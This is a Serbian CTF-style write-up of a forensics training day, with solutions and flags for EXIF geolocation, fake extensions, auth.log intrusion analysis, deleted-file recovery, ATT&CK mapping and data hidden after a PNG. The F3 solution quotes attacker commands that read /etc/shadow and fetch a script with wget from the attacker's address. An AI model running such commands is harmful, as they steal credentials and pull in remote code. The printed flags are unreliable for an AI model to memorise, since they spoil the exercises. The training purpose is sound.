# Dan 1 — Digitalna forenzika

**HUB201 Winter Cyber Camp · 14–18. decembar 2026 · Beograd**  
Osnovni trek · zvanični writeup

Kako se iz fajlova, diskova i logova rekonstruiše šta se dogodilo. Dan obuhvata pet zadataka dana (F1–F5) i dva bonus zadatka (BO1A–BO1B).

---

## F1 · Skrivena lokacija
**100 poena** · Digitalna forenzika

**Zadatak.** Žarko je sa letovanja poslao fotografiju „Žarkove uspomene sa letovanja“. Na slici nema table sa imenom mesta, ali fotografija pamti više nego što se na njoj vidi.

**Fajlovi:** `Zarkove_uspomene_sa_letovanja.jpg` (74 KB)

### Rešenje

- Metapodaci slike (EXIF) nose GPS:
```
exiftool Zarkove_uspomene_sa_letovanja.jpg
 # GPS Latitude 44 deg 6' 51.96" N
 # GPS Longitude 19 deg 59' 48.77" E
```

- Decimalne koordinate:
```
exiftool -n -GPSPosition Zarkove_uspomene_sa_letovanja.jpg
 # -> 44.114434 19.996881
```
 Na Windows-u: desni klik → Properties → Details → GPS.

- Unese se `44.114434, 19.996881` u OpenStreetMap/Google Maps → naziv mesta: **Divčibare** (teritorija Grada Valjeva)

**Odgovor:** `Divčibare`

---

## F2 · Lažna ekstenzija
**100 poena** · Digitalna forenzika

**Zadatak.** Žarko je sakrio tajni flag tako da niko ne može da ga nađe. Ostavio je samo fajl flag-here.ISO.

**Fajlovi:** `flag-here.ISO` (15 KB)

### Rešenje

- Pravi tip po magic bytes:
```
file flag-here.ISO # -> PDF document, version 1.7
 xxd flag-here.ISO | head -1 # -> 2550 4446 2d31 2e37 = %PDF-1.7
```
 Nije ISO, nego PDF.

- Otvori kao PDF (preimenuj u `.pdf`, ili u terminalu): `pdftotext flag-here.ISO -` Na jedinoj strani: `FLAG: WSK{skriveni__PDF}`.

**Flag:** `WSK{skriveni__PDF}`

---

## F3 · Ko je ušao
**200 poena** · Digitalna forenzika

**Zadatak.** Server sajberedu-srv01 je napadnut. U ~/test je njegov auth.log za jedno jutro: otkrij ko je ušao.

### Rešenje

- Neuspele prijave po izvornoj adresi: `grep 'Failed password' auth.log | awk '{for(i=1;i<NF;i++) if($i=="from") print $(i+1)}' | sort | uniq -c | sort -rn` Jedna adresa ima **110** neuspeha — `198.51.100.188` (brute force).

- Uspešne prijave: `grep 'Accepted' auth.log | awk '{for(i=1;i<NF;i++) if($i=="from") print $(i+1)}' | sort | uniq -c` Četiri adrese se prijavljuju javnim ključem (legitimno). `198.51.100.188` ima jednu prijavu, i to **lozinkom** — adresa koja je i brutovala i ušla.

- Potvrda redosleda: `grep -n 'Accepted password' auth.log` → red sa `Accepted password for admin from 198.51.100.188`, pa odmah `sudo ... cat /etc/shadow` i `wget http://198.51.100.188/x.sh`.

**Odgovor:** `198.51.100.188`

---

## F4 · Obrisani fajl
**200 poena** · Digitalna forenzika

**Zadatak.** Posle kancelarijske novogodišnje proslave ostao je Žarkov USB fleš. Neko je sa njega obrisao fajl, ali obrisano još ne znači i nestalo.

**Fajlovi:** `disk_usb.E01` (355 KB)

### Rešenje

#### Metoda B — The Sleuth Kit

```
sha256sum -c SHA256SUMS # OK
mmls disk_usb.E01 # Win95 FAT32 počinje na sektoru 2048
fls -r -d -o 2048 disk_usb.E01 # r/r * 39: Privatno/lozinke_NE_OTVARATI.txt (* = obrisan)
icat -o 2048 disk_usb.E01 39 # sadržaj: ... FLAG: WSK{0brisan_F4jl}
```

Broj ispred dvotačke (39) je inode. Ostali fajlovi nisu obrisani i nemaju flag.

#### Metoda A — Autopsy

New Case → Add Data Source → Disk Image → `disk_usb.E01` → stablo FAT32 (`USB_KANCEL`) ili Views → Deleted Files → folder `Privatno` → obrisan `lozinke_NE_OTVARATI.txt` → Text/Hex ili Extract.

**Flag:** `WSK{0brisan_F4jl}`

---

## F5 · Prepoznaj tehniku
**100 poena** · Digitalna forenzika

**Zadatak.** Tri kratke priče iz napada kakvi se stvarno dešavaju. Za svaku izaberi tehniku iz MITRE ATT&CK-a koja je najbolje opisuje.

### Rešenje

- P1 — Mejl „Faktura” sa Word prilogom; posle makroa se pokreće nepoznat program → **T1566.001 · Spearphishing Attachment**. (T1566.002 je link; T1190/T1133 su napadi na javne servise.)

- P2 — Zakazani zadatak u 6:00 pokreće napadačev program posle restarta → **T1053.005 · Scheduled Task**. (T1543.003 je servis; T1547.001 ide uz prijavu/start; T1098 je nalozi.)

- P3 — Pre šifrovanja obrisane rezervne kopije i shadow copies → **T1490 · Inhibit System Recovery**. (T1486 je šifrovanje; T1485 uništavanje; T1529 gašenje sistema.)

**Odgovor:** `T1566.001`

---

## BO1A · Sličica pamti
**100 poena** · Forenzika · težina: lako

**Zadatak.** Žarko prodaje stari laptop. Fotografisao ga je telefonom, a onda primetio da se u uglu vidi žuta ceduljica sa lozinkom. Pre objave oglasa je fotografiju isekao (crop) u aplikaciji na telefonu, tako da se ceduljica više ne vidi.

**Fajlovi:** `oglas_laptop.jpg` (509 KB)

**Šta uči:** EXIF ne čuva samo datum, telefon i GPS, nego i umanjenu kopiju slike (thumbnail). Neki programi pri sečenju (crop) promene sliku, a sličicu ostave staru, pa ona i dalje prikazuje ono što je isečeno. Poznat stvaran slučaj: 2003. voditeljka Cat Schwartz je objavila isečenu fotografiju, a sličica u EXIF-u je prikazivala celu.

### Rešenje

1. exiftool oglas_laptop.jpg -> postoji "Thumbnail Image (Binary data 60626 bytes)". Fotografija je 1840x1920, a sličica (kad se izvuče) 1024x768: drugačiji oblik kaže da je slika sečena posle snimanja.

2. exiftool -b -ThumbnailImage oglas_laptop.jpg > slicica.jpg

3. Otvori slicica.jpg: desno od laptopa, na zidu, su dve žute ceduljice u obliku srca, kojih na fotografiji iz oglasa nema. Flag je rukom napisan preko obe: početak WSK{exif na prvoj, ostatak na drugoj. Flag = oba dela spojena, bez razmaka.

Bez exiftool-a: sajt koji prikazuje EXIF sličicu (npr. Jeffrey's Image Metadata Viewer), ili ručno "isecanje" drugog JPEG-a iz fajla (bajtovi FF D8 ... FF D9 posle prvih).

**Flag:** `WSK{exif-4571ad}`

---

## BO1B · Slika sa prtljagom
**200 poena** · Forenzika · težina: srednje · ATT&CK: T1027

**Zadatak.** Posle skrivanja tajni u lažnu ekstenziju, Žarko je odlučio da malo zakomplikuje. Nacrtao je mapu sa blagom, ali mapa nema nikakvog smisla. Gde je stavio blago?

**Fajlovi:** `mapa.png`

**Šta uči:** potpis fajla (magic bytes) govori samo kako fajl POČINJE. Formati imaju i svoj kraj (PNG: blok IEND, JPEG: FF D9), a posle njega može da stoji bilo šta. Napadači tako kriju podatke i alate u slikama (ATT&CK T1027, Obfuscated Files or Information; srodno T1027.003 Steganography).

### Rešenje

1. file mapa.png -> PNG image data, 1280 x 714. Fajl je veći nego što slika te veličine treba.

2. xxd mapa.png | grep -A3 IEND -> odmah posle "IEND....B`.." počinje "PK..", potpis ZIP-a.

 (Ili: binwalk mapa.png, na svom računaru.)

3. unzip mapa.png -> raspakuje blago/poruka.txt (unzip upozori na "extra bytes at beginning", to je u redu).

 Ili tačno: grep -obUaP 'PK\x03\x04' mapa.png daje poziciju P, pa tail -c +(P+1) mapa.png > a.zip.

4. cat blago/poruka.txt -> "Flag: WSK{...}".

Na Windowsu: 7-Zip -> Open archive na mapa.png.

U terminalu unzip piše u ~/test (može, home je upisiv).

**Flag:** `WSK{7cdf1b37d5f1b36a}`
